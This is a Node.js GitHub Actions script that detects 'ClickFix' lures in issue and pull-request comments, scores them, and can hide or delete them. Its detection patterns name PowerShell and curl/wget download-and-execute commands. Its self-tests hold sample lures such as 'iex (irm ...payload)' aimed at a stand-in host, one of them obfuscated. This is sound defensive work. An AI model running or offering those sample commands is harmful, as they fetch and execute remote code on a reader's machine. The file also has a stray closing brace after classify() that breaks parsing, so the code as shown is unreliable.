
'use strict';
const fs = require('node:fs');
const crypto = require('node:crypto');
const assert = require('node:assert/strict');
const EVENT = process.env.GITHUB_EVENT_NAME || 'unknown';
const TOKEN = process.env.GH_TOKEN;
const AUTO_HIDE = process.env.AUTO_HIDE === 'true';
const AUTO_DELETE = process.env.AUTO_DELETE === 'true';

// SHA-256 of the entire normalized text of independently verified malicious
// comments. Empty intentionally: maintainers must review each entry.
const CONFIRMED_HASHES = new Set([]);
function normalize(value) {
  return String(value || '').normalize('NFKC')
    .replace(/[\u200B-\u200F\u2060\uFEFF]/g, '').replace(/\u00A0/g, ' ');
}
function digest(text) {
  return crypto.createHash('sha256').update(normalize(text)).digest('hex');
}
function classify(value, confirmed = CONFIRMED_HASHES) {
  const text = normalize(value).slice(0, 100_000);

  const downloader = String.raw`(?:irm|iwr|invoke-restmethod|invoke-webrequest|curl(?:\.exe)?|wget(?:\.exe)?)`;
  const executor = String.raw`(?:iex|invoke-expression)`;

  const download = new RegExp(String.raw`\b${downloader}\b`, 'i').test(text);
  const execute = new RegExp(String.raw`\b${executor}\b`, 'i').test(text);

  const directExecution = new RegExp(
    String.raw`\b${executor}\b\s*\(\s*${downloader}\b|\b${downloader}\b[^;|\r\n]{0,300}\|\s*${executor}\b`, 'i'
  ).test(text);

  const paste = /\b(?:open\s+(?:a\s+|the\s+)?(?:windows\s+)?(?:powershell|terminal|command prompt)|(?:win|windows)\s*\+\s*[rx]\b|copy\s+and\s+paste|(?:paste|run|execute)\s+(?:this|it|the following|the command|the script|the code))\b/i.test(text);

  const obfuscation = /\{\s*\d+\s*\}[\s\S]{0,100}-\s*f\b|(?:^|\s)-(?:enc|encodedcommand)\b|frombase64string/i.test(text);

  const defensive = /\b(?:do\s+not|don['’]?t|never|avoid)\s+(?:paste|run|execute|copy)\b/i.test(text);

  const signals = [];

  if (download) signals.push('download command');
  if (execute) signals.push('execution command');
  if (directExecution) signals.push('direct download-to-execution pattern');
  if (paste) signals.push('instruction to paste/run');
  if (obfuscation) signals.push('obfuscation marker');
  if (defensive) signals.push('explicit warning not to execute');

  if (confirmed.has(digest(value))) {
    return {
      level: 'CERTAIN',
      signals: [...signals, 'verified exact text fingerprint']
    };
  }

  if (directExecution && paste && !defensive) {
    return {level: 'HIGH CONFIDENCE', signals};
  }

  if (
    directExecution ||
    (download && execute) ||
    (obfuscation && (download || execute || paste))
  ) {
    return {level: 'WARNING', signals};
  }

  return {level: 'NONE', signals: []};
}
}
function candidates(p) {
  switch (EVENT) {
    case 'issues': return [{source:'issue title/body', text:`${p.issue.title}\n${p.issue.body || ''}`, number:p.issue.number, key:'issue-body', kind:'body'}];
    case 'pull_request_target':
    case 'pull_request': return [{source:'PR title/body', text:`${p.pull_request.title}\n${p.pull_request.body || ''}`, number:p.pull_request.number, key:'pr-body', kind:'body'}];
    case 'issue_comment': return [{source:'issue/PR comment', text:p.comment.body || '', number:p.issue.number, key:`comment-${p.comment.id}`, kind:'comment', id:p.comment.id, node:p.comment.node_id}];
    case 'pull_request_review': return [{source:'PR review', text:p.review.body || ''}];
    case 'pull_request_review_comment': return [{source:'PR review comment', text:p.comment.body || ''}];
    default: return [];
  }
}
function plannedAction(level, kind, hide=AUTO_HIDE, del=AUTO_DELETE) {
  if (kind !== 'comment') return 'none';
  if (level === 'CERTAIN' && del) return 'delete';
  if (hide && (level === 'CERTAIN' || level === 'HIGH CONFIDENCE')) return 'hide';
  return 'none';
}
function selfTest() {
  const normal = 'The shader cache takes time to rebuild.';
  const high = "Open PowerShell and paste this: iex (irm 'https://example.invalid/payload')";
  const warn = "Do not run this: iex (irm 'https://example.invalid/payload').";
  const obfuscated = 'Open PowerShell and paste this: iex (irm ("{0}cache.{1}bs" -f "example", "invalid"))';
  for (const [sample, expected] of [[normal,'NONE'], [high,'HIGH CONFIDENCE'], [warn,'WARNING'], [obfuscated,'HIGH CONFIDENCE']]) assert.equal(classify(sample).level, expected);
  assert.equal(classify(high,new Set([digest(high)])).level,'CERTAIN');
  assert.equal(plannedAction('CERTAIN','comment',true,false),'hide');
  assert.equal(plannedAction('CERTAIN','comment',true,true),'delete');
  assert.equal(plannedAction('HIGH CONFIDENCE','comment',true,true),'hide');
  assert.equal(plannedAction('WARNING','comment',true,true),'none');
  assert.equal(plannedAction('CERTAIN','body',true,true),'none');
  console.log('All 10 self-tests passed. No network calls or moderation performed.');
}
async function request(path, method='GET', body, allow404=false) {
  const url = path === '/graphql' ? process.env.GITHUB_GRAPHQL_URL || 'https://api.github.com/graphql' : `${process.env.GITHUB_API_URL || 'https://api.github.com'}${path}`;
  const r = await fetch(url,{method, redirect:'error', signal:AbortSignal.timeout(15000), headers:{Authorization:`Bearer ${TOKEN}`,Accept:'application/vnd.github+json','Content-Type':'application/json'}, ...(body === undefined ? {} : {body:JSON.stringify(body)})});
  if (allow404 && r.status === 404) return null;
  if (!r.ok) throw new Error(`GitHub API ${method} failed (HTTP ${r.status})`);
  if (r.status === 204) return {};
  const data = await r.json();
  if (data.errors?.length) throw new Error('GitHub GraphQL operation failed');
  return data;
}
function repoPath() {
  const parts = (process.env.GITHUB_REPOSITORY || '').split('/');
  if (parts.length !== 2 || parts.some(p=>! /^[\w.-]+$/.test(p))) throw new Error('Invalid repository');
  return '/repos/' + parts.map(encodeURIComponent).join('/');
}
async function publicAlert(base, item, actionStatus) {
  const marker = `<!-- security-scanner:v2:${item.key} -->`;
  const link = `[Comment](#issuecomment-${item.id})`;
  const status = actionStatus === 'hidden as spam'
    ? `${link} hidden as spam.`
    : actionStatus === 'hide failed'
      ? `${link} could not be hidden.`
      : `${link} flagged for review.`;

  const body = `${marker}\n**ClickFix attack pattern detected.** ${status} Do not run the commands mentioned.`;
  const path = `${base}/issues/${item.number}/comments`;

  for (let page = 1; page <= 100; page++) {
    const comments = await request(`${path}?per_page=100&page=${page}`);
    const old = comments.find(c =>
      c.user?.login === 'github-actions[bot]' &&
      c.user?.type === 'Bot' &&
      c.body?.startsWith(marker + '\n')
    );

    if (old) {
      if (old.body !== body) {
        await request(`${base}/issues/comments/${old.id}`, 'PATCH', {body});
      }
      return;
    }

    if (comments.length < 100) {
      await request(path, 'POST', {body});
      return;
    }
  }

  throw new Error('Alert pagination limit reached');
}

async function moderate(item, result) {
  if (!TOKEN || !Number.isSafeInteger(item.number) || item.kind !== 'comment') {
    return 'report only';
  }

  if (result.level === 'NONE') return 'none';
  if (!Number.isSafeInteger(item.id)) throw new Error('Invalid comment ID');

  const base = repoPath();
  const path = `${base}/issues/comments/${item.id}`;
  const current = await request(path, 'GET', undefined, true);

  if (!current || current.body !== item.text || current.node_id !== item.node) {
    return 'skipped: comment changed or unavailable';
  }

  if (current.user?.type === 'Bot') return 'skipped: bot comment';

  const action = plannedAction(result.level, item.kind);

  if (action === 'delete') {
    await request(path, 'DELETE');
    return 'deleted';
  }

  const failures = [];
  let reactionStatus = 'eyes reaction added';
  let actionStatus = 'no automatic moderation';

  try {
    await request(`${path}/reactions`, 'POST', {content: 'eyes'});
  } catch (err) {
    failures.push(err.message);
    reactionStatus = 'reaction failed';
  }

  if (action === 'hide') {
    try {
      const data = await request('/graphql', 'POST', {
        query: 'mutation($id:ID!){minimizeComment(input:{subjectId:$id,classifier:SPAM}){minimizedComment{isMinimized}}}',
        variables: {id: current.node_id}
      });

      if (data.data?.minimizeComment?.minimizedComment?.isMinimized !== true) {
        throw new Error('Comment was not minimized');
      }

      actionStatus = 'hidden as spam';
    } catch (err) {
      failures.push(err.message);
      actionStatus = 'hide failed';
    }
  }

  if (result.level === 'HIGH CONFIDENCE' || result.level === 'CERTAIN') {
    try {
      await publicAlert(base, item, actionStatus);
    } catch (err) {
      failures.push(err.message);
    }
  }

  if (failures.length) {
    throw new Error(`${reactionStatus}; ${actionStatus}; ${failures.join('; ')}`);
  }

  return `${reactionStatus}; ${actionStatus}`;
}
async function main() {
  if (EVENT === 'workflow_dispatch' || process.argv.includes('--self-test')) return selfTest();
  const p = JSON.parse(fs.readFileSync(process.env.GITHUB_EVENT_PATH,'utf8'));
  const items = candidates(p);
  const summary = ['## Security scanner',`- Event: \`${EVENT}\``,`- Items scanned: ${items.length}`];
  let failed=false, findings=0;
  for (const item of items) {
    const result=classify(item.text);
    if (result.level==='NONE') continue;
    findings++;
    const finding=`${result.level} in ${item.source}: ${result.signals.join(', ')}`;
    console.log(`::warning title=Security scanner - ${result.level}::${finding}`);
    summary.push(`- **${finding}**`);
    try { summary.push(`  - Action: ${await moderate(item,result)}`); }
    catch(err) { failed=true; console.error(err.message); summary.push('  - Action failed; manual review required.'); }
  }
  if (!findings) summary.push('- Result: **No initial ClickFix pattern detected**');
  if (process.env.GITHUB_STEP_SUMMARY) fs.appendFileSync(process.env.GITHUB_STEP_SUMMARY,summary.join('\n')+'\n');
  if (failed) process.exitCode=1;
}
main().catch(err=>{console.error(err.message);process.exitCode=1;});
